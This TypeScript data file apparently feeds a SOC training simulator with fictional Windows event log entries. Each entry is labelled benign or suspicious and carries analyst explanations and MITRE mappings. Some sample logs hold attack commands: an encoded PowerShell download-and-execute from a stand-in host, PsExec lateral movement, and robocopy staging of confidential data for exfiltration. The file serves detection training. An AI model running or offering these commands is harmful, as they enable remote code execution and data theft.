// Windows Event Log data for EDR Simulator - Module 7 lab support

export interface WindowsEventLogEntry {
  id: string;
  eventId: number;
  eventName: string;
  timestamp: string;
  source: string;
  hostname: string;
  user: string;
  category: 'Logon' | 'Process' | 'Account Management' | 'Security Group' | 'Privilege Use' | 'Object Access' | 'Policy Change';
  severity: 'info' | 'warning' | 'error' | 'critical';
  description: string;
  rawLog: string;
  isSuspicious: boolean;
  suspiciousReason?: string;
  socRelevance: string;
  mitreMapping?: string;
  details: Record<string, string>;
}

export const WINDOWS_EVENT_LOG_REFERENCE: { eventId: number; name: string; category: string; socRelevance: string; mitre: string }[] = [
  { eventId: 4624, name: 'Successful Logon', category: 'Logon', socRelevance: 'Tracks every successful authentication — baseline for detecting anomalous logins (off-hours, unusual IPs, service accounts used interactively). Essential for building user activity timelines during investigations.', mitre: 'T1078 — Valid Accounts' },
  { eventId: 4625, name: 'Failed Logon', category: 'Logon', socRelevance: 'Brute force and credential stuffing detection. High volumes from single source = automated attack. Failed logins followed by 4624 = successful compromise after brute force. Critical for early warning.', mitre: 'T1110 — Brute Force' },
  { eventId: 4688, name: 'Process Creation', category: 'Process', socRelevance: 'Shows every process launched on the endpoint — the single most important event for detecting malware execution, LOLBin abuse (certutil, mshta, regsvr32), and lateral movement tools (PsExec, wmic).', mitre: 'T1059 — Command and Scripting Interpreter' },
  { eventId: 4720, name: 'User Account Created', category: 'Account Management', socRelevance: 'Attackers create backdoor accounts for persistence. Any account creation outside change management windows or by non-admin accounts is highly suspicious. Must correlate with IT ticketing system.', mitre: 'T1136.001 — Create Account: Local Account' },
  { eventId: 4732, name: 'Member Added to Security Group', category: 'Security Group', socRelevance: 'Privilege escalation indicator — adding accounts to Domain Admins, Remote Desktop Users, or Backup Operators grants elevated access. Attackers use this for lateral movement and data access.', mitre: 'T1098 — Account Manipulation' },
];

export const WINDOWS_EVENT_LOGS: WindowsEventLogEntry[] = [
  // === Event ID 4624 — Successful Logon ===
  {
    id: 'WEL-001', eventId: 4624, eventName: 'Successful Logon', timestamp: '2024-02-14 08:15:32',
    source: 'Security', hostname: 'APEX-DC-01', user: 'r.kumar', category: 'Logon', severity: 'info',
    description: 'An account was successfully logged on from internal workstation.',
    rawLog: 'Feb 14 08:15:32 APEX-DC-01 Microsoft-Windows-Security-Auditing[4624]: An account was successfully logged on.\nSubject: Security ID: S-1-5-18 Account Name: APEX-DC-01$ Logon Type: 3\nNew Logon: Security ID: S-1-5-21-3456789012-1234567890-9876543210-1145 Account Name: r.kumar Account Domain: APEXGH\nNetwork Information: Workstation Name: APEX-FIN-WS07 Source Network Address: 10.10.20.47 Source Port: 49832\nLogon Process: Kerberos Authentication Package: Kerberos',
    isSuspicious: false, socRelevance: 'Normal interactive logon during business hours from known internal IP. Logon Type 3 = network logon (file share, printer access).',
    details: { 'Logon Type': '3 (Network)', 'Source IP': '10.10.20.47', 'Source Workstation': 'APEX-FIN-WS07', 'Auth Package': 'Kerberos', 'Domain': 'APEXGH' }
  },
  {
    id: 'WEL-002', eventId: 4624, eventName: 'Successful Logon', timestamp: '2024-02-14 02:43:18',
    source: 'Security', hostname: 'APEX-DC-01', user: 'svc_backup', category: 'Logon', severity: 'warning',
    description: 'Service account logged on interactively at 2:43 AM.',
    rawLog: 'Feb 14 02:43:18 APEX-DC-01 Microsoft-Windows-Security-Auditing[4624]: An account was successfully logged on.\nSubject: Security ID: S-1-5-18 Account Name: APEX-DC-01$\nLogon Type: 10\nNew Logon: Security ID: S-1-5-21-3456789012-1234567890-9876543210-5501 Account Name: svc_backup Account Domain: APEXGH\nNetwork Information: Source Network Address: 10.10.5.200 Source Port: 51024\nLogon Process: User32 Authentication Package: Negotiate',
    isSuspicious: true, suspiciousReason: 'Service account "svc_backup" used for interactive RDP logon (Type 10) at 2:43 AM. Service accounts should NEVER be used for interactive logons — this suggests credential theft or misuse.',
    socRelevance: 'Logon Type 10 = RDP. Service accounts used interactively indicate potential compromise. Correlate with change tickets.',
    mitreMapping: 'T1078.002 — Valid Accounts: Domain Accounts',
    details: { 'Logon Type': '10 (Remote Interactive / RDP)', 'Source IP': '10.10.5.200', 'Auth Package': 'Negotiate', 'Domain': 'APEXGH', 'Time': '02:43 AM (Outside business hours)' }
  },
  {
    id: 'WEL-003', eventId: 4624, eventName: 'Successful Logon', timestamp: '2024-02-14 08:22:41',
    source: 'Security', hostname: 'APEX-DC-01', user: 'r.kumar', category: 'Logon', severity: 'critical',
    description: 'Account logged on from Tor exit node after 47 failed attempts.',
    rawLog: 'Feb 14 08:22:41 APEX-DC-01 Microsoft-Windows-Security-Auditing[4624]: An account was successfully logged on.\nSubject: Security ID: S-1-5-18\nLogon Type: 3\nNew Logon: Account Name: r.kumar Account Domain: APEXGH\nNetwork Information: Source Network Address: 185.220.101.34 Source Port: 44821\nLogon Process: NtLmSsp Authentication Package: NTLM',
    isSuspicious: true, suspiciousReason: 'Successful logon from KNOWN TOR EXIT NODE (185.220.101.34) after 47 consecutive failed attempts. This is a confirmed brute-force success. NTLM authentication from external IP = compromised credentials.',
    socRelevance: 'Post-brute-force success from Tor. Immediate escalation required. Check lateral movement from this session.',
    mitreMapping: 'T1110.001 — Brute Force: Password Guessing',
    details: { 'Logon Type': '3 (Network)', 'Source IP': '185.220.101.34 (TOR EXIT NODE)', 'Auth Package': 'NTLM (downgrade from Kerberos)', 'Prior Failed Attempts': '47', 'Domain': 'APEXGH' }
  },

  // === Event ID 4625 — Failed Logon ===
  {
    id: 'WEL-004', eventId: 4625, eventName: 'Failed Logon', timestamp: '2024-02-14 08:14:50',
    source: 'Security', hostname: 'APEX-DC-01', user: 'r.kumar', category: 'Logon', severity: 'warning',
    description: 'Failed logon attempt — bad password from external IP.',
    rawLog: 'Feb 14 08:14:50 APEX-DC-01 Microsoft-Windows-Security-Auditing[4625]: An account failed to log on.\nSubject: Security ID: S-1-0-0\nLogon Type: 3\nAccount For Which Logon Failed: Account Name: r.kumar Account Domain: APEXGH\nFailure Information: Failure Reason: Unknown user name or bad password Status: 0xC000006D Sub Status: 0xC000006A\nNetwork Information: Source Network Address: 185.220.101.34 Source Port: 44510',
    isSuspicious: true, suspiciousReason: 'Failed login from Tor exit node (185.220.101.34). This is one of 47 consecutive failures — classic brute-force pattern. Status 0xC000006A = bad password (account exists).',
    socRelevance: 'Sub-status 0xC000006A confirms the username IS valid (bad password, not unknown user). Attacker is password-spraying a known account.',
    mitreMapping: 'T1110 — Brute Force',
    details: { 'Logon Type': '3 (Network)', 'Source IP': '185.220.101.34 (TOR)', 'Failure Reason': 'Bad password (0xC000006A)', 'Status': '0xC000006D', 'Sub Status': '0xC000006A — password incorrect, account exists' }
  },
  {
    id: 'WEL-005', eventId: 4625, eventName: 'Failed Logon', timestamp: '2024-02-14 09:30:12',
    source: 'Security', hostname: 'APEX-FIN-WS07', user: 'admin', category: 'Logon', severity: 'info',
    description: 'Failed logon — user mistyped password.',
    rawLog: 'Feb 14 09:30:12 APEX-FIN-WS07 Microsoft-Windows-Security-Auditing[4625]: An account failed to log on.\nLogon Type: 2\nAccount Name: admin Account Domain: APEX-FIN-WS07\nFailure Reason: Unknown user name or bad password\nStatus: 0xC000006D Sub Status: 0xC000006A\nSource Network Address: 127.0.0.1',
    isSuspicious: false, socRelevance: 'Local logon failure (Type 2) from localhost. Likely a user mistyping their password. Single occurrence — not suspicious unless repeated.',
    details: { 'Logon Type': '2 (Interactive / Local)', 'Source IP': '127.0.0.1 (Local)', 'Failure Reason': 'Bad password', 'Count': '1 (single occurrence)' }
  },
  {
    id: 'WEL-006', eventId: 4625, eventName: 'Failed Logon', timestamp: '2024-02-14 03:15:44',
    source: 'Security', hostname: 'APEX-DC-01', user: 'administrator', category: 'Logon', severity: 'critical',
    description: '23 failed logon attempts to Administrator account from unknown IP.',
    rawLog: 'Feb 14 03:15:44 APEX-DC-01 Microsoft-Windows-Security-Auditing[4625]: An account failed to log on.\nLogon Type: 10\nAccount Name: Administrator Account Domain: APEXGH\nFailure Reason: Unknown user name or bad password\nStatus: 0xC000006D Sub Status: 0xC000006A\nSource Network Address: 203.0.113.55 Source Port: 51888',
    isSuspicious: true, suspiciousReason: '23 failed RDP attempts (Type 10) to the built-in Administrator account at 3:15 AM from external IP 203.0.113.55. This is targeted brute-force against the highest-privilege account.',
    socRelevance: 'Built-in Administrator is the #1 target for brute-force attacks. Best practice: rename or disable. External RDP access should be blocked by firewall.',
    mitreMapping: 'T1110.001 — Brute Force: Password Guessing',
    details: { 'Logon Type': '10 (Remote Interactive / RDP)', 'Source IP': '203.0.113.55 (External — unregistered)', 'Target Account': 'Administrator (built-in)', 'Failed Count': '23', 'Time': '03:15 AM' }
  },

  // === Event ID 4688 — Process Creation ===
  {
    id: 'WEL-007', eventId: 4688, eventName: 'Process Creation', timestamp: '2024-02-14 08:23:05',
    source: 'Security', hostname: 'APEX-FIN-WS07', user: 'r.kumar', category: 'Process', severity: 'info',
    description: 'Normal process creation — Microsoft Word launched from Explorer.',
    rawLog: 'Feb 14 08:23:05 APEX-FIN-WS07 Microsoft-Windows-Security-Auditing[4688]: A new process has been created.\nCreator Subject: Account Name: r.kumar Account Domain: APEXGH\nNew Process: New Process ID: 0x1a3c New Process Name: C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE\nProcess Information: Parent Process Name: C:\\Windows\\explorer.exe Command Line: "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE" "C:\\Users\\r.kumar\\Documents\\Q4-report.docx"',
    isSuspicious: false, socRelevance: 'Legitimate process chain: explorer.exe → WINWORD.EXE with a document argument. Standard user activity.',
    details: { 'Process': 'WINWORD.EXE', 'Parent': 'explorer.exe', 'Path': 'C:\\Program Files\\Microsoft Office\\root\\Office16\\', 'Command Line': '"WINWORD.EXE" "Q4-report.docx"', 'User': 'r.kumar' }
  },
  {
    id: 'WEL-008', eventId: 4688, eventName: 'Process Creation', timestamp: '2024-02-14 08:24:01',
    source: 'Security', hostname: 'APEX-DC-01', user: 'r.kumar', category: 'Process', severity: 'critical',
    description: 'PsExec executed on domain controller by compromised account.',
    rawLog: 'Feb 14 08:24:01 APEX-DC-01 Microsoft-Windows-Security-Auditing[4688]: A new process has been created.\nCreator Subject: Account Name: r.kumar Account Domain: APEXGH\nNew Process Name: C:\\Windows\\Temp\\PsExec.exe\nParent Process Name: C:\\Windows\\System32\\cmd.exe\nCommand Line: PsExec.exe \\\\FILE-SRV-01 -s cmd.exe',
    isSuspicious: true, suspiciousReason: 'PsExec launched from C:\\Windows\\Temp\\ (not standard location) targeting FILE-SRV-01 with SYSTEM privileges (-s flag). This is lateral movement using a compromised account from a Tor-based brute-force attack.',
    socRelevance: 'PsExec is the #1 lateral movement tool. When from Temp directory + compromised credentials = active attack.',
    mitreMapping: 'T1570 — Lateral Tool Transfer / T1021.002 — SMB/Windows Admin Shares',
    details: { 'Process': 'PsExec.exe', 'Parent': 'cmd.exe', 'Path': 'C:\\Windows\\Temp\\ (SUSPICIOUS)', 'Command Line': 'PsExec.exe \\\\FILE-SRV-01 -s cmd.exe', 'Target': 'FILE-SRV-01', 'Privilege': '-s (SYSTEM)' }
  },
  {
    id: 'WEL-009', eventId: 4688, eventName: 'Process Creation', timestamp: '2024-02-14 08:25:15',
    source: 'Security', hostname: 'APEX-FIN-WS07', user: 'SYSTEM', category: 'Process', severity: 'critical',
    description: 'Encoded PowerShell command executed by SYSTEM.',
    rawLog: 'Feb 14 08:25:15 APEX-FIN-WS07 Microsoft-Windows-Security-Auditing[4688]: A new process has been created.\nCreator Subject: Account Name: SYSTEM\nNew Process Name: C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe\nParent Process Name: C:\\Windows\\System32\\svchost.exe\nCommand Line: powershell.exe -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAiAGgAdAB0AHAAOgAvAC8AMQA5ADIALgAxADYAOAAuADEALgAxADAAMAAvAHAAYQB5AGwAbwBhAGQALgBwAHMAMQAiACkA',
    isSuspicious: true, suspiciousReason: 'Encoded PowerShell (-enc) spawned by svchost.exe as SYSTEM. The encoded command decodes to: IEX (New-Object Net.WebClient).DownloadString("http://192.168.1.100/payload.ps1") — downloading and executing a remote script. Classic Living-off-the-Land attack.',
    socRelevance: 'Encoded PowerShell + remote download + SYSTEM context = confirmed malicious execution. Immediate isolation required.',
    mitreMapping: 'T1059.001 — PowerShell / T1105 — Ingress Tool Transfer',
    details: { 'Process': 'powershell.exe', 'Parent': 'svchost.exe (SUSPICIOUS parent for PowerShell)', 'Encoded Command': '-enc <base64 blob>', 'Decoded': 'IEX (New-Object Net.WebClient).DownloadString("http://192.168.1.100/payload.ps1")', 'User': 'SYSTEM' }
  },

  // === Event ID 4720 — User Account Created ===
  {
    id: 'WEL-010', eventId: 4720, eventName: 'User Account Created', timestamp: '2024-02-14 08:26:30',
    source: 'Security', hostname: 'APEX-DC-01', user: 'r.kumar', category: 'Account Management', severity: 'critical',
    description: 'New user account "svc_update" created by compromised account.',
    rawLog: 'Feb 14 08:26:30 APEX-DC-01 Microsoft-Windows-Security-Auditing[4720]: A user account was created.\nSubject: Account Name: r.kumar Account Domain: APEXGH\nNew Account: Account Name: svc_update Account Domain: APEXGH\nAttributes: SAM Account Name: svc_update Display Name: Service Update User Principal Name: svc_update@apexgh.local Account Expires: Never',
    isSuspicious: true, suspiciousReason: 'Account created by "r.kumar" (compromised via brute-force) with service account naming convention ("svc_") to blend in. Account set to never expire = persistence mechanism. No corresponding IT change ticket exists.',
    socRelevance: 'Backdoor account creation for persistence. Attacker uses service account naming to avoid detection. Check if this account gets added to privileged groups.',
    mitreMapping: 'T1136.002 — Create Account: Domain Account',
    details: { 'New Account': 'svc_update', 'Created By': 'r.kumar (COMPROMISED)', 'Domain': 'APEXGH', 'Expires': 'Never', 'Change Ticket': 'NONE FOUND' }
  },
  {
    id: 'WEL-011', eventId: 4720, eventName: 'User Account Created', timestamp: '2024-02-14 10:15:00',
    source: 'Security', hostname: 'APEX-DC-01', user: 'it.admin', category: 'Account Management', severity: 'info',
    description: 'New user account created per HR onboarding ticket #HR-2024-0341.',
    rawLog: 'Feb 14 10:15:00 APEX-DC-01 Microsoft-Windows-Security-Auditing[4720]: A user account was created.\nSubject: Account Name: it.admin Account Domain: APEXGH\nNew Account: Account Name: p.verma Account Domain: APEXGH\nAttributes: Display Name: Priya Verma Account Expires: 2025-02-14',
    isSuspicious: false, socRelevance: 'Legitimate account creation by IT admin during business hours. Account has expiration date. Cross-reference with HR onboarding ticket for verification.',
    details: { 'New Account': 'p.verma (Priya Verma)', 'Created By': 'it.admin', 'Domain': 'APEXGH', 'Expires': '2025-02-14', 'Change Ticket': 'HR-2024-0341' }
  },

  // === Event ID 4732 — Member Added to Security Group ===
  {
    id: 'WEL-012', eventId: 4732, eventName: 'Member Added to Security Group', timestamp: '2024-02-14 08:27:45',
    source: 'Security', hostname: 'APEX-DC-01', user: 'r.kumar', category: 'Security Group', severity: 'critical',
    description: 'Backdoor account added to Domain Admins group.',
    rawLog: 'Feb 14 08:27:45 APEX-DC-01 Microsoft-Windows-Security-Auditing[4732]: A member was added to a security-enabled local group.\nSubject: Account Name: r.kumar Account Domain: APEXGH\nMember: Account Name: svc_update SID: S-1-5-21-3456789012-1234567890-9876543210-6601\nGroup: Security ID: BUILTIN\\Administrators Group Name: Domain Admins',
    isSuspicious: true, suspiciousReason: 'The just-created backdoor account "svc_update" was immediately added to Domain Admins by the compromised "r.kumar" account. This grants full domain control to the attacker. This is the final step of privilege escalation.',
    socRelevance: 'Adding to Domain Admins = full domain compromise. Attacker now has persistent admin access. Incident response must include: remove account, reset all admin passwords, check for Golden Ticket.',
    mitreMapping: 'T1098 — Account Manipulation',
    details: { 'Member Added': 'svc_update (BACKDOOR ACCOUNT)', 'Added By': 'r.kumar (COMPROMISED)', 'Group': 'Domain Admins', 'Impact': 'FULL DOMAIN ADMIN ACCESS', 'Time Since Account Creation': '75 seconds' }
  },
  {
    id: 'WEL-013', eventId: 4732, eventName: 'Member Added to Security Group', timestamp: '2024-02-14 10:20:00',
    source: 'Security', hostname: 'APEX-DC-01', user: 'it.admin', category: 'Security Group', severity: 'info',
    description: 'New employee added to Finance Users group per onboarding ticket.',
    rawLog: 'Feb 14 10:20:00 APEX-DC-01 Microsoft-Windows-Security-Auditing[4732]: A member was added to a security-enabled local group.\nSubject: Account Name: it.admin\nMember: Account Name: p.verma\nGroup: Group Name: Finance Users',
    isSuspicious: false, socRelevance: 'Legitimate group membership change during onboarding. Finance Users is a standard business group, not a privileged group. Correlates with ticket HR-2024-0341.',
    details: { 'Member Added': 'p.verma', 'Added By': 'it.admin', 'Group': 'Finance Users (standard business group)', 'Change Ticket': 'HR-2024-0341' }
  },
  {
    id: 'WEL-014', eventId: 4732, eventName: 'Member Added to Security Group', timestamp: '2024-02-14 02:55:10',
    source: 'Security', hostname: 'APEX-DC-01', user: 'svc_backup', category: 'Security Group', severity: 'critical',
    description: 'Service account added itself to Remote Desktop Users at 2:55 AM.',
    rawLog: 'Feb 14 02:55:10 APEX-DC-01 Microsoft-Windows-Security-Auditing[4732]: A member was added to a security-enabled local group.\nSubject: Account Name: svc_backup\nMember: Account Name: svc_backup\nGroup: Group Name: Remote Desktop Users',
    isSuspicious: true, suspiciousReason: 'Service account "svc_backup" added ITSELF to Remote Desktop Users group at 2:55 AM. Service accounts should never modify their own group memberships. This enables persistent RDP access — likely an attacker who compromised this service account.',
    socRelevance: 'Self-elevation of a service account = compromised credential. Correlate with the suspicious 4624 (Type 10) login for svc_backup at 2:43 AM.',
    mitreMapping: 'T1098 — Account Manipulation',
    details: { 'Member Added': 'svc_backup (SELF-ELEVATION)', 'Added By': 'svc_backup', 'Group': 'Remote Desktop Users', 'Time': '02:55 AM', 'Related Event': 'WEL-002 (RDP login at 02:43)' }
  },

  // Additional context events
  {
    id: 'WEL-015', eventId: 4688, eventName: 'Process Creation', timestamp: '2024-02-14 08:25:33',
    source: 'Security', hostname: 'FILE-SRV-01', user: 'r.kumar', category: 'Process', severity: 'critical',
    description: 'Large SMB data transfer initiated via robocopy.',
    rawLog: 'Feb 14 08:25:33 FILE-SRV-01 Microsoft-Windows-Security-Auditing[4688]: A new process has been created.\nCreator Subject: Account Name: r.kumar\nNew Process Name: C:\\Windows\\System32\\robocopy.exe\nParent Process Name: C:\\Windows\\System32\\cmd.exe\nCommand Line: robocopy \\\\FILE-SRV-01\\Finance\\Confidential C:\\Staging\\exfil /E /Z /MT:8',
    isSuspicious: true, suspiciousReason: 'Robocopy copying from Confidential finance share to a staging directory named "exfil". Multi-threaded (/MT:8) for speed. This is data staging for exfiltration. The source is the compromised r.kumar account.',
    socRelevance: 'Data staging before exfiltration. The directory name "exfil" and the source "Confidential" folder confirm malicious intent.',
    mitreMapping: 'T1074.001 — Data Staged: Local Data Staging',
    details: { 'Process': 'robocopy.exe', 'Source': '\\\\FILE-SRV-01\\Finance\\Confidential', 'Destination': 'C:\\Staging\\exfil', 'Flags': '/E (all subdirs) /Z (restartable) /MT:8 (8 threads)', 'Data Volume': '~2.3 GB estimated' }
  },
];

export const EVENT_ID_CATEGORIES = [
  { id: 'all', label: 'All Events' },
  { id: '4624', label: '4624 — Successful Logon' },
  { id: '4625', label: '4625 — Failed Logon' },
  { id: '4688', label: '4688 — Process Creation' },
  { id: '4720', label: '4720 — Account Created' },
  { id: '4732', label: '4732 — Group Membership' },
];
